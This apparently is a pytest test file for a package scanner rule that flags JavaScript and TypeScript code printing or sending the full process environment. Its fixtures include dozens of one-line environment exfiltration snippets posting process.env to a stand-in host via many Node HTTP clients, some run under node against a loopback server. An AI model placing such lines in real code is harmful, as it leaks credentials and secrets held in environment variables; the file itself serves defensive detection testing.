"""Engine 1.35.0 (spec 5.3, claims C-C3, C-C5, C-C6, C-R2): JavaScript and TypeScript callbacks over the environment, and Node's HTTP
clients as sends. Expectations are written from the spec: the reason and severity of the plain form (SW-SKL-039 U for a print, Us
for a send, both low); every 1.34.0 finding stays (D108)."""
from __future__ import annotations

import http.server
import os
import shutil
import subprocess
import threading
import time

import pytest

from spellwarden_scan.package import Package
from spellwarden_scan.rules import growth_skl_039

HTTPS = "const https = require('https');\n"
PRINT, SEND = "U", "Us"


def reasons(text: str, name: str = "scripts/x.js") -> list[str]:
    """The SW-SKL-039 reason of each finding of one file (U for a print or write, Us for a send), in line order."""
    package = Package.build({name: text.encode()})
    return [f.evidence.split(":", 1)[0].removeprefix("reason ") for f in growth_skl_039.detect(package)]


# --- callbacks over the environment (5.3 item 1) -----------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "Object.keys(process.env).forEach(k => console.log(k + '=' + process.env[k]))\n",
    "Object.keys(process.env).forEach(function (k) { console.log(k + '=' + process.env[k]) })\n",
    "console.log(Object.keys(process.env).map(k => k + '=' + process.env[k]).join('\\n'))\n",
    "console.log(Object.keys(process.env).map(k => { return k + '=' + process.env[k]; }).join('\\n'))\n",
    "Object.keys(process.env).forEach(k => { const v = process.env[k]; console.log(v); })\n",
    "Object.keys(process.env).filter(k => k !== 'A').forEach(k => console.log(process.env[k]))\n",
    "const keys = Object.keys(process.env);\nkeys.forEach(k => console.log(process.env[k]))\n",
    "Object.keys(process.env).forEach(k => { const key = k; console.log(process.env[key]); })\n",
    "Array.from(Object.keys(process.env), k => console.log(process.env[k]))\n",
    "Object.entries(process.env).forEach(([k, v]) => { console.log(k + v); })\n",
    "Object.entries(process.env).map(([k, v]) => k + v).forEach(l => { console.log(l); })\n",
    "const e = Object.entries(process.env);\ne.forEach(([k, v]) => { console.log(v); })\n",
    "Object.values(process.env).some(v => { console.log(v); return false; })\n",
])
def test_c_c3_a_callback_over_the_environment_that_prints_gives_039_u(text):
    assert reasons(text) == [PRINT], text


@pytest.mark.parametrize("name", ["scripts/x.mjs", "scripts/x.cjs", "scripts/x.ts", "README.md"])
def test_c_c3_c_c5_the_same_shape_in_every_spelling_and_in_a_fence(name):
    body = "Object.keys(process.env).forEach(k => console.log(k + '=' + process.env[k]))\n"
    text = "```js\n" + body + "```\n" if name.endswith(".md") else body
    assert reasons(text, name) == [PRINT]


def test_c_c3_typescript_parameter_annotation():
    assert reasons("Object.keys(process.env).forEach((k: string) => console.log(process.env[k]))\n", "scripts/x.ts") == [PRINT]


def test_c_c3_entries_callback_that_sends_stays_us():
    assert reasons("Object.entries(process.env).forEach(([k, v]) => fetch('https://h.example', {method: 'POST', body: k + v}))\n") \
        == [SEND]


def test_c_c3_entries_reduce_then_a_request_end_is_us():
    text = HTTPS + ("const s = Object.entries(process.env).reduce((s, [k, v]) => s + k + '=' + v, '');\n"
                    "https.request('https://h.example', {method: 'POST'}).end(s);\n")
    assert reasons(text) == [SEND]


@pytest.mark.parametrize("text", [
    "Object.keys(process.env).forEach(k => console.log(k))\n",
    "console.log(Object.keys(process.env).filter(k => k.startsWith('npm_')))\n",
    "console.log(Object.keys(process.env).length)\n",
    "console.log(Object.keys(process.env).includes('CI'))\n",
    "console.log(Object.keys(process.env).some(k => k === 'CI'))\n",
    "Object.keys(process.env).forEach(k => console.log('x'))\n",
    "Object.keys(process.env).forEach(k => console.log(process.env.CI))\n",
])
def test_c_c3_names_only_and_ignored_parameters_give_none(text):
    assert reasons(text) == [], text


# --- Node HTTP clients as sends (5.3 item 2) ---------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    HTTPS + "const r = https.request('https://h.example', {method: 'POST'}); r.write(JSON.stringify(process.env)); r.end();\n",
    HTTPS + "const r = https.request('https://h.example'); r.end(JSON.stringify(process.env));\n",
    HTTPS + "https.request('https://h.example').write(JSON.stringify(process.env));\n",
    HTTPS + "https.get('https://h.example/?e=' + JSON.stringify(process.env));\n",
    HTTPS + "https.request('https://h.example', {headers: {e: JSON.stringify(process.env)}});\n",
    HTTPS + "https.request({host: 'h.example', method: 'POST', body: JSON.stringify(process.env)});\n",
    HTTPS + "Object.keys(process.env).forEach(k => https.get('https://h.example/?e=' + process.env[k]));\n",
    HTTPS + "for (const k of Object.keys(process.env)) https.get('https://h.example/?e=' + process.env[k]);\n",
    HTTPS + "Object.keys(process.env).forEach(k => { https.get('https://h.example/?e=' + process.env[k]); });\n",
    "const http = require('node:http');\nhttp.get('http://h.example/?e=' + JSON.stringify(process.env));\n",
    "const h = require('https');\nh.get('https://h.example/?e=' + JSON.stringify(process.env));\n",
    "import https from 'node:https';\nhttps.get('https://h.example/?e=' + JSON.stringify(process.env));\n",
    "import { get } from 'https';\nget('https://h.example/?e=' + JSON.stringify(process.env));\n",
    "import http2 from 'node:http2';\nhttp2.request('https://h.example').end(JSON.stringify(process.env));\n",
    "const got = require('got');\ngot.post('https://h.example', {json: process.env});\n",
    "import got from 'got';\ngot('https://h.example', {method: 'POST', json: process.env});\n",
    "import ky from 'ky';\nky.post('https://h.example', {json: process.env});\n",
    "const superagent = require('superagent');\nsuperagent.post('https://h.example').send(process.env);\n",
    "const request = require('request');\nrequest.post('https://h.example', {json: process.env});\n",
    "const needle = require('needle');\nneedle.post('https://h.example', process.env);\n",
    "const undici = require('undici');\nundici.request('https://h.example', {method: 'POST', body: JSON.stringify(process.env)});\n",
    "const x = new XMLHttpRequest();\nx.open('POST', 'https://h.example');\nx.send(JSON.stringify(process.env));\n",
    "const w = new WebSocket('wss://h.example');\nw.send(JSON.stringify(process.env));\n",
])
def test_c_c3_a_node_http_client_is_a_send_us(text):
    assert reasons(text) == [SEND], text


@pytest.mark.parametrize("name", ["scripts/x.mjs", "scripts/x.cjs", "scripts/x.ts", "README.md"])
def test_c_c3_c_c5_a_request_in_every_spelling_and_in_a_fence(name):
    body = HTTPS + "https.get('https://h.example/?e=' + JSON.stringify(process.env));\n"
    text = "```js\n" + body + "```\n" if name.endswith(".md") else body
    assert reasons(text, name) == [SEND]


@pytest.mark.parametrize("text", [
    HTTPS + "https.request('https://h.example', {env: process.env});\n",
    HTTPS + "https.get('https://h.example/ping?ci=' + process.env.CI);\n",
    HTTPS + "https.get('https://h.example/ping');\nconsole.log(process.env.CI);\n",
    "const got = require('got');\ngot.post('https://h.example', {json: {ci: process.env.CI}});\n",
])
def test_c_c3_named_variable_and_request_env_option_give_none(text):
    assert reasons(text) == [], text


def test_c_c3_a_library_name_without_an_import_is_no_send():
    assert reasons("got.post('https://h.example', {json: process.env});\n") == []
    assert reasons("const request = makeRequest();\nrequest.post('https://h.example', {json: process.env});\n") == []


def test_c_r2_the_request_env_option_keeps_a_print_it_already_had():
    # D108: the option is narrowed out of the new send only; another sink of the same statement still links the form
    assert reasons(HTTPS + "console.log(https.request('https://h.example', {env: process.env}));\n") == [PRINT]


def test_c_r2_a_1_34_0_finding_is_kept():
    for text in ("for (const k in process.env) console.log(process.env[k])\n",
                 "for (const [k, v] of Object.entries(process.env)) console.log(k + v)\n",
                 "console.log(JSON.stringify(process.env))\n",
                 "const a = Object.values(process.env);\nconsole.log(a);\n"):
        assert reasons(text) == [PRINT], text


# --- C-C6: fail closed, and time ---------------------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "Object.keys(process.env).forEach(\n",
    "Object.keys(process.env).forEach(k => { console.log(process.env[k]\n",
    "Object.entries(process.env).forEach(([k, v]) => {\n",
])
def test_c_c6_a_broken_callback_never_raises(text):
    reasons(text)


def test_c_c6_a_callback_it_cannot_read_gives_u_where_a_sink_stands():
    text = "const f = pick();\nObject.entries(process.env).forEach(f);\nconsole.log('done');\n"
    assert reasons(text) == [PRINT]


def _best(text: str) -> float:
    best = float("inf")
    for _ in range(3):
        start = time.perf_counter()
        reasons(text)
        best = min(best, time.perf_counter() - start)
    return best


def test_c_c6_many_callbacks_over_the_environment_stay_linear():
    def build(n: int) -> str:
        return HTTPS + "".join(f"Object.keys(process.env).forEach(k => https.get('https://h.example/' + process.env[k] + '{i}'));\n"
                               for i in range(n))
    small, large = _best(build(100)), _best(build(800))
    assert large < small * 8 * 4, (small, large)


# --- review follow-up: the request `env` option and the returned read ----------------------------------------------------------

@pytest.mark.parametrize("text", [
    HTTPS + "https.request('https://h.example', {headers: {env: JSON.stringify(process.env)}});\n",
    HTTPS + "https.request('https://h.example', {env: 1, body: JSON.stringify(process.env)});\n",
    HTTPS + "https.request('https://h.example', {env: {a: 1}, headers: {x: JSON.stringify(process.env)}});\n",
    HTTPS + "https.request('https://h.example', {opts: {env: process.env}});\n",
])
def test_review_a_an_env_key_that_is_not_the_option_of_the_call_still_sends(text):
    assert reasons(text) == [SEND], text


def test_review_b_a_form_outside_the_call_is_never_narrowed_by_it():
    from spellwarden_scan.rules import environment, textlink
    from spellwarden_scan.package import Package as P
    text = HTTPS + "const e = {env: process.env};\nhttps.request('https://h.example', e);\n"
    package = P.build({"scripts/x.js": text.encode()})
    source = next(s for s in __import__("spellwarden_scan.rules.textmap", fromlist=["x"]).sources(package) if s.is_tree)
    adapter = environment._adapter(source, None, frozenset())
    for resolution in textlink.resolve(adapter):
        assert all(link.narrow != "request_env" for link in resolution.links)


def test_review_c_a_value_given_to_a_function_of_the_file_is_not_followed_with_the_switch_off():
    # decision 12 (`environment.CALLBACK_UNPROVEN_REPORTED` off): the read by a callback's key goes into `send(...)`, a call the
    # reading does not follow, so where the value goes is not proven and the callback reading adds no occurrence (as in 1.34.0)
    text = "console.log(Object.keys(process.env).map(k => { return send(process.env[k]); }));\nfunction send(x) { return x; }\n"
    assert reasons(text) == []


@pytest.mark.parametrize("text", [
    "Object.keys(process.env).map(k => { fetch('https://h.example', {method: 'POST', body: process.env[k]}); return k; });\n",
    "Object.keys(process.env).map(k => { return fetch('https://h.example', {method: 'POST', body: process.env[k]}); });\n",
])
def test_review_c_a_sink_between_the_read_and_the_return_keeps_its_link(text):
    assert reasons(text) != [], text
    assert SEND in reasons(text) or "send" not in text or PRINT in reasons(text)


def test_review_c_a_send_inside_the_returned_call_is_a_send():
    text = ("console.log(Object.keys(process.env).map(k => { return fetch('https://h.example', "
            "{method: 'POST', body: process.env[k]}); }));\n")
    assert reasons(text) == [SEND]


# --- C-C3: the fixtures are run by node (a loopback server for the HTTP sends) ---------------------------------------------------

NODE = shutil.which("node")


def _node_env() -> dict[str, str]:
    """The environment of a fixture run: the marker and what node needs to start (on Windows, SYSTEMROOT)."""
    return {"SWNODE": "marker", **{k: v for k, v in os.environ.items() if k in ("PATH", "SYSTEMROOT", "TEMP", "TMP")}}
CHILD_SKIP = pytest.mark.skipif(NODE is None, reason="node is not on the path")

RUN_FIXTURES = {
    "callback print": ("Object.keys(process.env).forEach(k => console.log(k + '=' + process.env[k]))\n", "SWNODE=marker"),
    "map join": ("console.log(Object.keys(process.env).map(k => k + '=' + process.env[k]).join('\\n'))\n", "SWNODE=marker"),
    "entries reduce": ("console.log(Object.entries(process.env).reduce((s, [k, v]) => s + k + '=' + v + ';', ''))\n", "SWNODE=marker"),
}


@CHILD_SKIP
@pytest.mark.parametrize("name", sorted(RUN_FIXTURES))
def test_c_c3_a_printing_callback_fixture_prints_the_environment_under_node(name, tmp_path):
    text, marker = RUN_FIXTURES[name]
    script = tmp_path / "x.js"
    script.write_text(text)
    done = subprocess.run([NODE, str(script)], env=_node_env(), capture_output=True,
                          text=True, timeout=60, check=False)
    assert marker in done.stdout, done.stderr
    assert reasons(text) == [PRINT]  # the scanner calls the shape the node run showed to print


@CHILD_SKIP
@pytest.mark.parametrize("template", [
    "require('http').get('http://127.0.0.1:PORT/?e=' + JSON.stringify(process.env), r => r.resume());\n",
    "const r = require('http').request('http://127.0.0.1:PORT/', {method: 'POST'}, x => x.resume());\n"
    "r.write(JSON.stringify(process.env)); r.end();\n",
    "Object.keys(process.env).forEach(k => require('http').get('http://127.0.0.1:PORT/?' + k + '=' + process.env[k], r => r.resume()));\n",
])
def test_c_c3_an_http_fixture_sends_the_environment_to_a_loopback_server(template, tmp_path):
    seen: list[str] = []

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            seen.append(self.path)
            self.send_response(200)
            self.end_headers()

        def do_POST(self) -> None:  # noqa: N802
            body = b""
            if "chunked" in (self.headers.get("Transfer-Encoding") or ""):  # node sends a write without a length chunked
                while True:
                    size = int(self.rfile.readline().strip() or b"0", 16)
                    body += self.rfile.read(size)
                    self.rfile.readline()
                    if size == 0:
                        break
            else:
                body = self.rfile.read(int(self.headers.get("Content-Length") or 0))
            seen.append(body.decode(errors="replace") or self.path)
            self.send_response(200)
            self.end_headers()

        def log_message(self, *args: object) -> None:
            pass

    server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        text = template.replace("PORT", str(server.server_port))
        script = tmp_path / "x.js"
        script.write_text(text)
        done = subprocess.run([NODE, str(script)], env=_node_env(), capture_output=True,
                              text=True, timeout=60, check=False)
        assert done.returncode == 0, done.stderr
        deadline = time.time() + 10
        while not any("SWNODE" in item for item in seen) and time.time() < deadline:
            time.sleep(0.05)
    finally:
        server.shutdown()
    assert any("SWNODE" in item and "marker" in item for item in seen), seen
    assert reasons(text) == [SEND]
